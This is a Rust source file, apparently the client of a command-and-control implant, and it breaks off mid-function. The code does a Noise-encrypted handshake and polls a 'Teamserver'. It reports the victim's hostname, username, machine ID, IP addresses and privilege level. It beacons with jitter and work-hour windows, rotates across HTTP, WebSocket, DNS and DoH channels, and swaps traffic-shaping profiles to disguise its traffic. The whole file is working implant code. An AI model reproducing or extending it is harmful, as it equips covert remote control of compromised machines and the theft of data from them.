use std::time::{Duration, Instant};

use base64::Engine;
use prost::Message;

use rand::Rng;

use crate::capability;
use crate::carrier::{CarrierState, ShapingCtx, ShapingMode};
use crate::config::{EndpointState, ImplantConfig, Keys};
use crate::noise::{CipherState, Initiator};
use crate::pb;
use crate::serverkey;
use crate::shaping;
use crate::wire;

pub enum ClientError {
    TransportLost,
    EpochConflict,
    Rejected(u16, String),
    Other(String),
}

impl std::fmt::Display for ClientError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            ClientError::TransportLost => write!(f, "transport lost"),
            ClientError::EpochConflict => write!(f, "key epoch conflict"),
            ClientError::Rejected(s, m) => write!(f, "rejected status {s}: {m}"),
            ClientError::Other(m) => write!(f, "{m}"),
        }
    }
}

impl From<wire::WireError> for ClientError {
    fn from(e: wire::WireError) -> Self { ClientError::Other(e.to_string()) }
}

fn snippet(data: &[u8]) -> String {
    String::from_utf8_lossy(&data[..data.len().min(200)]).trim().to_string()
}

#[derive(Debug, Clone)]
struct StagedShaping {
    rollout_id: String,
    listener_id: String,
    profile_id: String,
    version: u32,
    profile: shaping::Profile,
    gate_key: Vec<u8>,
    max_failures: u32,
    attempts: u32,
}

#[derive(Debug, Clone)]
struct BaselineShaping {
    profile: Option<shaping::Profile>,
    version: u32,
    beacon: bool,
    edge_key: Vec<u8>,
}

pub struct Client {
    cfg: ImplantConfig,
    keys: Keys,
    http: reqwest::Client,
    /// Separate client for OOB chunk PUTs: redirects are followed manually in
    /// blobout so the hub bearer token never leaks across redirects.
    oob_http: reqwest::Client,
    carrier: CarrierState,
    endpoints: Vec<EndpointState>,
    endpoint_idx: usize,
    peer_static: [u8; 32],
    previous_peer_static: Option<[u8; 32]>,
    pub server_key_epoch: u32,
    rejected_server_key_epoch: u32,
    send: Option<CipherState>,
    recv: Option<CipherState>,
    pub session_id: String,
    transport_id: String,
    send_seq: u64,
    last_recv_seq: u64,
    pub epoch: u32,
    pub rekey_to: u32,
    pub sleep_sec: u32,
    pub jitter_pct: u32,
    pub long_tail_pct: u32,
    pub work_window: String,
    work_window_obj: Option<crate::hbpolicy::Window>,
    handshake_at: Option<Instant>,
    bytes_since_rekey: u64,
    pub blob_kbps: u32,
    pub tasks_per_min: u32,
    profile: Option<shaping::Profile>,
    pub profile_version: u32,
    edge_key: Vec<u8>,
    beacon: bool,
    staged_shaping: Option<StagedShaping>,
    baseline_shaping: Option<BaselineShaping>,
    candidate_active: bool,
    pub probe_due: bool,
    probe_retry_after_report: bool,
    rollout_deadline: Option<Instant>,
}

fn build_http_client(
    cfg: &ImplantConfig,
    tls_fp: Option<&crate::tls::TlsFingerprintConfig>,
    timeout: Duration,
    no_redirect: bool,
) -> Result<reqwest::Client, String> {
    let mut builder = reqwest::Client::builder().timeout(timeout);
    if let Some(raw) = cfg.proxy_url.as_ref().filter(|p| !p.trim().is_empty()) {
        let p = reqwest::Proxy::all(raw.trim()).map_err(|e| format!("config: proxy: {e}"))?;
        builder = builder.proxy(p);
    }
    builder = crate::tls::apply_to_reqwest(builder, tls_fp)?;
    if no_redirect {
        builder = builder.redirect(reqwest::redirect::Policy::none());
    }
    builder.build().map_err(|e| format!("http client: {e}"))
}

impl Client {
    pub fn new(mut cfg: ImplantConfig) -> Result<Self, String> {
        let keys = cfg.keys()?;
        let proxy = match cfg.proxy_url.as_ref().map(|s| s.trim()).filter(|s| !s.is_empty()) {
            Some(raw) => Some(crate::proxy::ProxyConfig::parse(raw)?),
            None => None,
        };
        let tls_fp = crate::tls::TlsFingerprintConfig::parse_option(&cfg.tls_fingerprint)?;
        let mut profile: Option<shaping::Profile> = None;
        let mut profile_version = 0u32;
        let mut edge_key: Vec<u8> = Vec::new();
        let mut beacon = false;
        if let Some(edge) = cfg.edge.as_ref() {
            let key = base64::engine::general_purpose::STANDARD
                .decode(edge.gate_key.trim())
                .map_err(|e| format!("config: decode edge gate_key: {e}"))?;
            if key.len() != 32 {
                return Err("config: edge gate_key must be 32 bytes".into());
            }
            let first = edge
                .profiles
                .first()
                .ok_or_else(|| "config: edge config requires at least one profile".to_string())?;
            let mut spec = first.spec.clone();
            spec.normalize().map_err(|e| format!("config: edge profile: {e}"))?;
            profile = Some(spec);
            profile_version = first.version;
            edge_key = key;
        }
        if let Some(b) = cfg.beacon_shaping.as_ref() {
            if cfg.edge.is_some() {
                return Err("config: edge and beacon_shaping are mutually exclusive".into());
            }
            let key = base64::engine::general_purpose::STANDARD
                .decode(b.gate_key.trim())
                .map_err(|e| format!("config: decode beacon gate_key: {e}"))?;
            if key.len() != 32 {
                return Err("config: beacon gate_key must be 32 bytes".into());
            }
            let mut spec = b.spec.clone();
            spec.normalize().map_err(|e| format!("config: beacon_shaping profile: {e}"))?;
            profile = Some(spec);
            profile_version = if b.version == 0 { 1 } else { b.version };
            edge_key = key;
            beacon = true;
        }
        let http = build_http_client(&cfg, tls_fp.as_ref(), Duration::from_secs(20), false)?;
        let oob_http = build_http_client(&cfg, tls_fp.as_ref(), Duration::from_secs(30), true)?;
        let endpoints = cfg.endpoint_states();
        if endpoints.is_empty() {
            return Err("config: no endpoint available for Rust Workhorse carrier".into());
        }
        cfg.proxy_url = None;
        cfg.edge = None;
        cfg.beacon_shaping = None;
        let carrier = CarrierState::new(proxy, tls_fp);
        let mut client = Self {
            keys, http, oob_http, carrier, endpoints, endpoint_idx: 0,
            peer_static: keys_config_peer(&cfg)?,
            previous_peer_static: None,
            server_key_epoch: cfg.peer_static_epoch(),
            rejected_server_key_epoch: 0,
            send: None, recv: None,
            session_id: String::new(), transport_id: String::new(),
            send_seq: 0, last_recv_seq: 0, epoch: 0, rekey_to: 0,
            sleep_sec: cfg.sleep_sec, jitter_pct: cfg.jitter_pct,
            long_tail_pct: 0, work_window: String::new(), work_window_obj: None,
            handshake_at: None, bytes_since_rekey: 0,
            blob_kbps: 0, tasks_per_min: 0,
            profile, profile_version, edge_key, beacon,
            staged_shaping: None, baseline_shaping: None, candidate_active: false,
            probe_due: false, probe_retry_after_report: false, rollout_deadline: None,
            cfg,
        };
        client.adopt_persisted_server_key();
        Ok(client)
    }

    fn current_endpoint(&self) -> EndpointState {
        self.endpoints[self.endpoint_idx % self.endpoints.len()].clone()
    }

    fn rotate_endpoint(&mut self) {
        if self.endpoints.len() > 1 {
            self.endpoint_idx = (self.endpoint_idx + 1) % self.endpoints.len();
        }
    }

    pub fn set_endpoints(&mut self, candidates: &[pb::EndpointCandidate]) {
        let now = capability::now_unix();
        let mut next: Vec<EndpointState> = Vec::new();
        for ep in candidates {
            let uri = ep.uri.trim().trim_end_matches('/').to_string();
            if uri.is_empty() {
                continue;
            }
            if let Some(nb) = ep.not_before.as_ref() {
                if now < nb.seconds { continue; }
            }
            if let Some(ex) = ep.expires_at.as_ref() {
                if ex.seconds > 0 && now > ex.seconds { continue; }
            }
            let mut tr = ImplantConfig::derive_transport(&uri, &ep.transport);
            if ep.transport.trim().is_empty() && self.profile.is_some() && !self.beacon && tr == "http" {
                tr = "edge".into();
            }
            if !matches!(tr.as_str(), "http" | "ws" | "wss" | "edge" | "edge-ws" | "tcp" | "doh" | "dohs" | "dns" | "pipe") {
                continue;
            }
            next.push(EndpointState { url: uri, transport: tr, priority: ep.priority });
        }
        if next.is_empty() {
            return;
        }
        next.sort_by_key(|e| e.priority);
        self.endpoints = next;
        self.endpoint_idx = 0;
    }

    pub fn reset_transport(&mut self) {
        self.carrier.reset();
        self.send = None;
        self.recv = None;
        self.session_id.clear();
        self.transport_id.clear();
        self.send_seq = 0;
        self.last_recv_seq = 0;
        self.epoch = 0;
        self.rekey_to = 0;
        self.bytes_since_rekey = 0;
    }

    fn shaping_mode_for(&self, ep: &EndpointState) -> Option<ShapingMode> {
        let _profile = self.profile.as_ref()?;
        if self.beacon {
            return Some(ShapingMode::Beacon);
        }
        let tr = ep.transport.as_str();
        let lower = ep.url.to_lowercase();
        let url_is_ws = lower.starts_with("ws://") || lower.starts_with("wss://");
        let edge_ws = matches!(tr, "ws" | "wss" | "edge-ws") || (url_is_ws && matches!(tr, "" | "edge"));
        let edge_http = !edge_ws && matches!(tr, "" | "edge");
        if edge_ws || edge_http { Some(ShapingMode::Edge) } else { None }
    }

    pub async fn post(&mut self, path: &str, body: Vec<u8>, transport_id: Option<&str>) -> Result<(Vec<u8>, u16), ClientError> {
        let ep = self.current_endpoint();
        let shape = self.shaping_mode_for(&ep).map(|mode| ShapingCtx {
            profile: self.profile.as_ref().expect("shaping mode requires profile"),
            gate_key: &self.edge_key,
            listener_id: &self.cfg.listener_id,
            version: self.profile_version,
            mode,
        });
        match self.carrier.post(&self.http, &ep, path, body, transport_id, shape).await {
            Ok(out) => Ok(out),
            Err(e) => {
                self.rotate_endpoint();
                Err(ClientError::Other(e))
            }
        }
    }

    pub async fn handshake(&mut self, requested_epoch: u32) -> Result<(), ClientError> {
        let peer = self.peer_static;
        match self.handshake_with_peer(peer, requested_epoch).await {
            Ok(()) => Ok(()),
            Err(err) => {
                if let Some(prev) = self.previous_peer_static {
                    if prev != self.peer_static {
                        if self.handshake_with_peer(prev, requested_epoch).await.is_ok() {
                            self.peer_static = prev;
                            self.previous_peer_static = None;
                            return Ok(());
                        }
                    }
                }
                Err(err)
            }
        }
    }

    async fn handshake_with_peer(&mut self, peer_static: [u8; 32], requested_epoch: u32) -> Result<(), ClientError> {
        let target_host = self.cfg.target_host().unwrap_or_default();
        let report = collect_checkin(&self.cfg, target_host);
        let report_bytes = report.encode_to_vec();
        let mut initiator = Initiator::new(self.keys.static_private, self.keys.static_public, peer_static);
        let msg1 = initiator.write_message1(&report_bytes)?;
        let req = pb::HandshakeMessage { noise_message: msg1, key_epoch: requested_epoch, server_key_epoch: 0 };
        let (data, status) = self.post("/v1/handshake", req.encode_to_vec(), None).await?;
        if status == 409 {
            return Err(ClientError::EpochConflict);
        }
        if status != 200 {
            return Err(ClientError::Rejected(status, snippet(&data)));
        }
        let resp = pb::HandshakeMessage::decode(data.as_slice()).map_err(|e| ClientError::Other(format!("handshake response: {e}")))?;
        let (ack_bytes, send, recv) = initiator.read_message2(&resp.noise_message)?;
        let ack = pb::CheckinAck::decode(ack_bytes.as_slice()).map_err(|e| ClientError::Other(format!("checkin ack: {e}")))?;
        if ack.session_id.is_empty() || ack.transport_id.is_empty() {
            return Err(ClientError::Other("checkin ack missing session/transport id".into()));
        }
        self.peer_static = peer_static;
        self.send = Some(send);
        self.recv = Some(recv);
        self.session_id = ack.session_id;
        self.transport_id = ack.transport_id;
        self.send_seq = 0;
        self.last_recv_seq = 0;
        self.epoch = if resp.key_epoch == 0 { 1 } else { resp.key_epoch };
        if resp.server_key_epoch > 0 {
            self.server_key_epoch = resp.server_key_epoch;
            self.rejected_server_key_epoch = 0;
        }
        self.rekey_to = 0;
        self.handshake_at = Some(Instant::now());
        self.bytes_since_rekey = 0;
        if ack.sleep_sec > 0 {
            self.sleep_sec = ack.sleep_sec.min(86400);
        }
        if ack.jitter_pct > 0 {
            self.jitter_pct = ack.jitter_pct.min(90);
        }
        Ok(())
    }

    pub fn build_poll_bundle(&self, results: &[pb::TaskResult], controls: &[pb::ControlMessage], extra_frames: &[pb::Frame]) -> Result<pb::FrameBundle, ClientError> {
        let mut frames = Vec::new();
        let hb = pb::Heartbeat {
            session_id: self.session_id.clone(),
            sleep_sec: self.sleep_sec,
            jitter_pct: self.jitter_pct,
            sent_at: Some(capability::now_timestamp()),
            agent_version: crate::agent_version(),
        };
        let hb_payload = pb::ControlMessage { body: Some(pb::control_message::Body::Heartbeat(hb)) }.encode_to_vec();
        frames.push(wire::make_frame(pb::FrameType::Control, pb::FramePriority::P0, 1, "", hb_payload));
        let mut seq = 2u64;
        for cm in controls {
            let payload = cm.encode_to_vec();
            frames.push(wire::make_frame(pb::FrameType::Control, pb::FramePriority::P0, seq, "", payload));
            seq += 1;
        }
        for res in results {
            let payload = res.encode_to_vec();
            frames.push(wire::make_frame(pb::FrameType::Task, pb::FramePriority::TaskResult, seq, &res.task_id, payload));
            seq += 1;
        }
        for extra in extra_frames {
            frames.push(extra.clone());
        }
        let bundle = pb::FrameBundle { version: wire::BUNDLE_VERSION, frames };
        wire::validate_frame_bundle(&bundle)?;
        Ok(bundle)
    }

    pub async fn poll(&mut self, bundle: &pb::FrameBundle) -> Result<pb::FrameBundle, ClientError> {
        let (Some(send), Some(recv)) = (self.send.clone(), self.recv.clone()) else {
            return Err(ClientError::TransportLost);
        };
        if self.transport_id.is_empty() {
            return Err(ClientError::TransportLost);
        }
        let plain = wire::encode_frame_bundle(bundle)?;
        self.send_seq += 1;
        let seq = self.send_seq;
        let ct = send.seal(seq, &plain)?;
        let req = pb::SealedEnvelope { key_epoch: self.epoch, sequence: seq, ciphertext: ct }.encode_to_vec();
        let transport_id = self.transport_id.clone();
        let (data, status) = self.post("/v1/poll", req, Some(&transport_id)).await?;
        self.bytes_since_rekey += seq_size(&data) as u64;
        if status == 401 || status == 404 || status == 409 {
            return Err(ClientError::TransportLost);
        }
        if status != 200 {
            return Err(ClientError::Rejected(status, snippet(&data)));
        }
        let env = pb::SealedEnvelope::decode(data.as_slice()).map_err(|e| ClientError::Other(format!("poll envelope: {e}")))?;
        if env.sequence <= self.last_recv_seq {
            return Err(ClientError::Other("replayed poll response".into()));
        }
        let resp_plain = recv.open(env.sequence, &env.ciphertext)?;
        self.last_recv_seq = env.sequence;
        let bundle = wire::decode_frame_bundle(&resp_plain)?;
        Ok(bundle)
    }

    pub fn should_rekey(&self) -> bool {
        if self.epoch == 0 { return false; }
        if let Some(t) = self.handshake_at {
            if t.elapsed() >= Duration::from_secs(self.cfg.effective_rekey_after_sec() as u64) {
                return true;
            }
        }
        let max_bytes = self.cfg.effective_rekey_after_bytes();
        max_bytes > 0 && self.bytes_since_rekey >= max_bytes
    }

    pub fn apply_heartbeat_policy(&mut self, p: &pb::HeartbeatPolicy) -> Result<(), String> {
        if p.sleep_sec == 0 {
            self.sleep_sec = self.cfg.sleep_sec;
            self.jitter_pct = self.cfg.jitter_pct;
            self.long_tail_pct = 0;
            self.work_window.clear();
            self.work_window_obj = None;
            return Ok(());
        }
        if p.sleep_sec > crate::hbpolicy::MAX_SLEEP_SEC {
            return Err("heartbeat policy: sleep_sec out of range".into());
        }
        if p.jitter_pct > crate::hbpolicy::MAX_JITTER_PCT {
            return Err("heartbeat policy: jitter_pct out of range".into());
        }
        if p.long_tail_pct > crate::hbpolicy::MAX_LONG_TAIL_PCT {
            return Err("heartbeat policy: long_tail_pct out of range".into());
        }
        let window = crate::hbpolicy::parse_window(&p.work_window)?;
        self.sleep_sec = p.sleep_sec;
        self.jitter_pct = p.jitter_pct;
        self.long_tail_pct = p.long_tail_pct;
        self.work_window = window
            .as_ref()
            .map(|w| w.as_str().to_string())
            .unwrap_or_default();
        self.work_window_obj = window;
        Ok(())
    }

    pub fn apply_server_key_update(&mut self, upd: &pb::ServerKeyUpdate) -> Result<bool, String> {
        let epoch = upd.epoch;
        if epoch == 0 || epoch <= self.server_key_epoch {
            return Ok(false);
        }
        if epoch == self.rejected_server_key_epoch {
            return Ok(false);
        }
        let Some(cold_root) = self.keys.cold_root else {
            self.rejected_server_key_epoch = epoch;
            return Err("no cold-root verify key configured; ignoring server key update".into());
        };
        if upd.public_key.len() != 32 || upd.signature.len() != 64 {
            self.rejected_server_key_epoch = epoch;
            return Err("invalid server key update payload".into());
        }
        let ok = serverkey::verify_rotation(&cold_root, epoch, &upd.public_key, &upd.signature)
            .map_err(|e| e.to_string())?;
        if !ok {
            self.rejected_server_key_epoch = epoch;
            return Err("invalid server key update signature".into());
        }
        let mut new_peer = [0u8; 32];
        new_peer.copy_from_slice(&upd.public_key);
        self.previous_peer_static = Some(self.peer_static);
        self.peer_static = new_peer;
        self.server_key_epoch = epoch;
        self.rejected_server_key_epoch = 0;
        self.persist_server_key();
        if self.epoch > 0 && self.rekey_to <= self.epoch {
            self.rekey_to = self.epoch + 1;
        }
        Ok(true)
    }

    fn adopt_persisted_server_key(&mut self) {
        if self.cfg.config_path.trim().is_empty() {
            return;
        }
        let path = format!("{}.peerkey", self.cfg.config_path);
        let Ok(raw) = std::fs::read_to_string(path) else { return };
        let Ok(v) = serde_json::from_str::<serde_json::Value>(&raw) else { return };
        let epoch = v.get("epoch").and_then(|x| x.as_u64()).unwrap_or(0) as u32;
        let Some(pk_val) = v.get("public_key") else { return };
        let decoded: Option<Vec<u8>> = match pk_val {
            serde_json::Value::String(s) => base64::engine::general_purpose::STANDARD.decode(s).ok(),
            serde_json::Value::Array(arr) => arr.iter().map(|x| x.as_u64().map(|n| n as u8)).collect(),
            _ => None,
        };
        let Some(pk) = decoded else { return };
        if epoch <= self.server_key_epoch || pk.len() != 32 {
            return;
        }
        let mut new_peer = [0u8; 32];
        new_peer.copy_from_slice(&pk);
        self.previous_peer_static = Some(self.peer_static);
        self.peer_static = new_peer;
        self.server_key_epoch = epoch;
    }

    fn persist_server_key(&self) {
        if self.cfg.config_path.trim().is_empty() || self.server_key_epoch == 0 {
            return;
        }
        let b64 = base64::engine::general_purpose::STANDARD.encode(self.peer_static);
        let raw = format!("{{\"epoch\":{},\"public_key\":\"{}\"}}", self.server_key_epoch, b64);
        let _ = std::fs::write(format!("{}.peerkey", self.cfg.config_path), raw);
    }

    pub fn idle_sleep(&self) -> Duration {
        let mut base_secs = self.sleep_sec.max(1) as f64;
        if base_secs < 0.2 { base_secs = 0.2; }
        let mut base = Duration::from_secs_f64(base_secs);
        let jitter_pct = self.jitter_pct as f64;
        if jitter_pct > 0.0 {
            let jitter = base.mul_f64(jitter_pct / 100.0);
            let max_ms = (jitter.as_secs_f64() * 1000.0) as i64;
            if max_ms > 0 {
                let delta_ms = rand::thread_rng().gen_range(-max_ms..=max_ms);
                let millis = base.as_millis() as i64 + delta_ms;
                base = Duration::from_millis(millis.max(100) as u64);
            }
        }
        if self.long_tail_pct > 0 {
            let pct = self.long_tail_pct.min(400) as f64 / 100.0;
            let u: f64 = rand::thread_rng().gen::<f64>();
            let extra = base.as_secs_f64() * pct * u * u * u;
            base = Duration::from_secs_f64(base.as_secs_f64() + extra);
        }
        let now: chrono::DateTime<chrono::Utc> = std::time::SystemTime::now().into();
        crate::hbpolicy::next_idle_sleep(now, base, self.work_window_obj.as_ref())
    }
}

fn seq_size(data: &[u8]) -> usize { data.len() }

fn keys_config_peer(cfg: &ImplantConfig) -> Result<[u8; 32], String> {
    let raw = base64::engine::general_purpose::STANDARD
        .decode(cfg.server_public_key.trim())
        .map_err(|e| format!("config: decode server_public_key: {e}"))?;
    if raw.len() != 32 {
        return Err("config: server_public_key must be 32 bytes".into());
    }
    let mut out = [0u8; 32];
    out.copy_from_slice(&raw);
    Ok(out)
}

fn collect_checkin(cfg: &ImplantConfig, target_host: String) -> pb::CheckinReport {
    let hostname = std::env::var("COMPUTERNAME")
        .or_else(|_| std::env::var("HOSTNAME"))
        .unwrap_or_default();
    let hostname = if hostname.is_empty() {
        std::fs::read_to_string("/proc/sys/kernel/hostname").map(|s| s.trim().to_string()).unwrap_or_default()
    } else { hostname };
    let who = capability::whoami();
    let os_family = if cfg!(windows) { "windows" } else { "linux" };
    let arch = if cfg!(target_arch = "x86_64") { "amd64".to_string() } else { std::env::consts::ARCH.to_string() };
    let integrity = if capability::elevated() { "high" } else { "medium" };
    pb::CheckinReport {
        implant_uuid: cfg.implant_uuid.clone(),
        hostname,
        os_family: os_family.to_string(),
        os_build: capability::os_build(),
        arch,
        username: who.username,
        uid: who.uid,
        machine_id: capability::machine_id(),
        agent_version: crate::agent_version(),
        sleep_sec: cfg.sleep_sec,
        jitter_pct: cfg.jitter_pct,
        ip_addresses: capability::local_ipv4_addresses(&target_host),
        integrity: integrity.to_string(),
        started_at: Some(capability::now_timestamp()),
    }
}

const SHAPING_PROBE_DEFAULT_TIMEOUT_MS: u64 = 30_000;
const SHAPING_PROBE_MAX_TIMEOUT_MS: u64 = 600_000;

fn shaping_probe_control(
    rollout_id: &str,
    profile_id: &str,
    version: u32,
    ok: bool,
    status: i32,
    err_msg: &str,
    err_code: &str,
    attempts: u32,
) -> pb::ControlMessage {
    pb::ControlMessage {
        body: Some(pb::control_message::Body::ShapingProbeResult(pb::ShapingProbeResult {
            rollout_id: rollout_id.to_string(),
            profile_id: profile_id.to_string(),
            version,
            ok,
            error: err_msg.to_string(),
            http_status: status,
            error_code: err_code.to_string(),
            attempts,
        })),
    }
}

fn endpoint_supports_shaping_probe(ep: &EndpointState) -> bool {
    let tr = ep.transport.to_lowercase();
    if matches!(tr.as_str(), "tcp" | "doh" | "dohs" | "doh+http") {
        return false;
    }
    let lower = ep.url.to_lowercase();
    !(lower.starts_with("tcp://")
        || lower.starts_with("doh://")
        || lower.starts_with("dohs://")
        || lower.starts_with("doh+http://"))
}

fn endpoint_uses_ws_style(ep: &EndpointState) -> bool {
    let tr = ep.transport.to_lowercase();
    if matches!(tr.as_str(), "ws" | "wss") {
        return true;
    }
    let lower = ep.url.to_lowercase();
    lower.starts_with("ws://") || lower.starts_with("wss://")
}

impl Client {
    pub fn oob_http(&self) -> &reqwest::Client {
        &self.oob_http
    }

    pub fn candidate_active(&self) -> bool {
        self.candidate_active
    }

    pub fn has_staged_shaping(&self) -> bool {
        self.staged_shaping.is_some()
    }

    pub fn rollout_recent(&self) -> bool {
        match self.rollout_deadline {
            Some(deadline) => Instant::now() < deadline + Duration::from_secs(10),
            None => true,
        }
    }

    pub fn probe_retry_after_report(&self) -> bool {
        self.probe_retry_after_report
    }

    /// Applies one in-band canary shaping directive. Returns an immediate
    /// report only when STAGE is rejected (invalid profile/gate key or an
    /// unsupported carrier); COMMIT/ROLLBACK are processed in place.
    pub fn apply_shaping_directive(&mut self, dir: &pb::ShapingProfileDirective) -> Option<pb::ControlMessage> {
        let action = dir.action.trim().to_ascii_uppercase();
        let rollout_id = dir.rollout_id.trim().to_string();
        let profile_id = dir.profile_id.trim().to_string();
        let version = dir.version;
        match action.as_str() {
            "STAGE" => {
                if let Some(st) = self.staged_shaping.as_ref() {
                    if st.rollout_id == rollout_id && st.profile_id == profile_id && st.version == version {
                        eprintln!("shaping canary stage duplicate ignored rollout_id={rollout_id} profile={profile_id} version={version}");
                        return None;
                    }
                }
                if !dir.listener_id.is_empty() && !self.cfg.listener_id.is_empty() && dir.listener_id != self.cfg.listener_id {
                    let msg = format!("listener mismatch: directive={} implant={}", dir.listener_id, self.cfg.listener_id);
                    return Some(shaping_probe_control(&rollout_id, &profile_id, version, false, 0, &msg, "E_PROFILE_INVALID", 0));
                }
                let spec = match shaping::parse_profile(dir.spec_json.as_bytes()) {
                    Ok(p) => p,
                    Err(e) => return Some(shaping_probe_control(&rollout_id, &profile_id, version, false, 0, &e, "E_PROFILE_INVALID", 0)),
                };
                if dir.gate_key.is_empty() {
                    return Some(shaping_probe_control(&rollout_id, &profile_id, version, false, 0, "directive missing listener gate key", "E_PROFILE_INVALID", 0));
                }
                let ep = self.current_endpoint();
                if !endpoint_supports_shaping_probe(&ep) {
                    let msg = format!("carrier {:?} does not support shaped canary probes", ep.transport);
                    return Some(shaping_probe_control(&rollout_id, &profile_id, version, false, 0, &msg, "E_PROFILE_UNSUPPORTED", 0));
                }
                if endpoint_uses_ws_style(&ep) && (!spec.method_allowed("GET") || spec.paths.is_empty()) {
                    return Some(shaping_probe_control(
                        &rollout_id, &profile_id, version, false, 0,
                        "candidate profile must allow GET on a path for shaped WebSocket probes",
                        "E_PROFILE_UNSUPPORTED", 0,
                    ));
                }
                if self.candidate_active {
                    self.restore_baseline_shaping();
                }
                if self.baseline_shaping.is_none() {
                    self.baseline_shaping = Some(BaselineShaping {
                        profile: self.profile.clone(),
                        version: self.profile_version,
                        beacon: self.beacon,
                        edge_key: self.edge_key.clone(),
                    });
                }
                let max_failures = if dir.max_failures == 0 { 2 } else { dir.max_failures };
                let timeout_ms = if dir.probe_timeout_ms == 0 {
                    SHAPING_PROBE_DEFAULT_TIMEOUT_MS
                } else {
                    (dir.probe_timeout_ms as u64).min(SHAPING_PROBE_MAX_TIMEOUT_MS)
                };
                if let Some(old) = self.staged_shaping.as_mut() {
                    for b in old.gate_key.iter_mut() {
                        *b = 0;
                    }
                }
                self.staged_shaping = Some(StagedShaping {
                    rollout_id: rollout_id.clone(),
                    listener_id: dir.listener_id.clone(),
                    profile_id: profile_id.clone(),
                    version,
                    profile: spec,
                    gate_key: dir.gate_key.clone(),
                    max_failures,
                    attempts: 0,
                });
                self.probe_due = true;
                self.probe_retry_after_report = false;
                self.rollout_deadline = Some(Instant::now() + Duration::from_millis(timeout_ms));
                eprintln!("shaping canary profile staged rollout_id={rollout_id} profile={profile_id} version={version} max_failures={max_failures}");
                None
            }
            "COMMIT" => {
                let matches_staged = self
                    .staged_shaping
                    .as_ref()
                    .map(|st| {
                        (rollout_id.is_empty() || st.rollout_id == rollout_id)
                            && (profile_id.is_empty() || st.profile_id == profile_id)
                            && (version == 0 || st.version == version)
                    })
                    .unwrap_or(false);
                if matches_staged {
                    if !self.candidate_active {
                        let _ = self.activate_staged_profile();
                    }
                    self.clear_rollout_state();
                    eprintln!("shaping canary profile committed rollout_id={rollout_id} profile={profile_id} version={version}");
                    return None;
                }
                if !dir.spec_json.is_empty() && !dir.gate_key.is_empty() {
                    if let Ok(spec) = shaping::parse_profile(dir.spec_json.as_bytes()) {
                        self.carrier.close_ws();
                        self.profile = Some(spec);
                        self.profile_version = version;
                        self.edge_key = dir.gate_key.clone();
                        self.beacon = true;
                        self.clear_rollout_state();
                        eprintln!("shaping canary profile committed from directive rollout_id={rollout_id} profile={profile_id} version={version}");
                    }
                }
                None
            }
            "ROLLBACK" => {
                let matches = self
                    .staged_shaping
                    .as_ref()
                    .map(|st| {
                        (rollout_id.is_empty() || st.rollout_id == rollout_id)
                            && (profile_id.is_empty() || st.profile_id == profile_id)
                            && (version == 0 || st.version == version)
                    })
                    .unwrap_or(false);
                if matches || self.candidate_active {
                    self.restore_baseline_shaping();
                    self.clear_rollout_state();
                    eprintln!("shaping canary profile rolled back rollout_id={rollout_id} profile={profile_id} version={version}");
                }
                None
            }
            _ => None,
        }
    }

    fn restore_baseline_shaping(&mut self) {
        if let Some(base) = self.baseline_shaping.take() {
            self.carrier.close_ws();
            self.profile = base.profile;
            self.profile_version = base.version;
            self.beacon = base.beacon;
            self.edge_key = base.edge_key;
        }
        self.candidate_active = false;
        self.probe_due = false;
        self.probe_retry_after_report = false;
        self.rollout_deadline = None;
    }

    fn clear_rollout_state(&mut self) {
        if let Some(st) = self.staged_shaping.as_mut() {
            for b in st.gate_key.iter_mut() {
                *b = 0;
            }
        }
        self.staged_shaping = None;
        self.baseline_shaping = None;
        self.candidate_active = false;
        self.probe_due = false;
        self.probe_retry_after_report = false;
        self.rollout_deadline = None;
    }

    fn activate_staged_profile(&mut self) -> bool {
        let Some(st) = self.staged_shaping.clone() else { return false };
        if self.baseline_shaping.is_none() {
            self.baseline_shaping = Some(BaselineShaping {
                profile: self.profile.clone(),
                version: self.profile_version,
                beacon: self.beacon,
                edge_key: self.edge_key.clone(),
            });
        }
        self.carrier.close_ws();
        self.profile = Some(st.profile);
        self.profile_version = st.version;
        self.edge_key = st.gate_key;
        self.beacon = true;
        self.candidate_active = true;
        true
    }

    /// Starts one probe attempt for a staged candidate: activates the staged
    /// profile and increments its attempt counter.
    pub fn begin_probe_attempt(&mut self) -> bool {
        if !(self.probe_due && self.staged_shaping.is_some() && !self.candidate_active) {
            return false;
        }
        self.probe_due = false;
        if !self.activate_staged_profile() {
            return false;
        }
        if let Some(st) = self.staged_shaping.as_mut() {
            st.attempts = st.attempts.saturating_add(1);
        }
        true
    }

    pub fn probe_success_report(&self, status: u16) -> Option<pb::ControlMessage> {
        self.probe_report_for_staged(true, status as i32, "", "")
    }

    fn probe_report_for_staged(&self, ok: bool, status: i32, err_msg: &str, err_code: &str) -> Option<pb::ControlMessage> {
        let st = self.staged_shaping.as_ref()?;
        Some(shaping_probe_control(
            &st.rollout_id, &st.profile_id, st.version, ok, status, err_msg, err_code, st.attempts,
        ))
    }

    /// Restores the baseline after a failed probe and schedules a retry (or
    /// clears local staging after max_failures; Teamserver then auto-rolls back).
    pub fn finish_probe_failure(&mut self, status: u16, err_msg: &str, err_code: &str) -> Option<pb::ControlMessage> {
        let report = self.probe_report_for_staged(false, status as i32, err_msg, err_code);
        let (attempts, max_failures) = self
            .staged_shaping
            .as_ref()
            .map(|st| (st.attempts, st.max_failures))
            .unwrap_or((0, 0));
        self.restore_baseline_shaping();
        if self.staged_shaping.is_none() || attempts >= max_failures {
            self.clear_rollout_state();
        } else {
            self.probe_retry_after_report = true;
        }
        report
    }

    /// Must be called after processing poll response frames: a failure report
    /// triggers another probe attempt while attempts remain.
    pub fn after_poll_control(&mut self) {
        if self.probe_retry_after_report && self.staged_shaping.is_some() && !self.candidate_active {
            self.probe_retry_after_report = false;
            let attempts = self.staged_shaping.as_ref().map(|st| st.attempts).unwrap_or(0);
            let max_failures = self.staged_shaping.as_ref().map(|st| st.max_failures).unwrap_or(0);
            if attempts < max_failures {
                self.probe_due = true;
            }
        }
    }

    /// Sends one poll bundle using the current (candidate) shaping config
    /// without turning non-200 statuses into TransportLost, so a blocked
    /// candidate can be reported and rolled back cleanly. Returns
    /// `Err((http_status, message))`.
    pub async fn poll_probe(&mut self, bundle: &pb::FrameBundle) -> Result<pb::FrameBundle, (u16, String)> {
        let (Some(send), Some(recv)) = (self.send.clone(), self.recv.clone()) else {
            return Err((0, "implant: probe transport not established".into()));
        };
        if self.transport_id.is_empty() {
            return Err((0, "implant: probe transport not established".into()));
        }
        let plain = wire::encode_frame_bundle(bundle).map_err(|e| (0, e.to_string()))?;
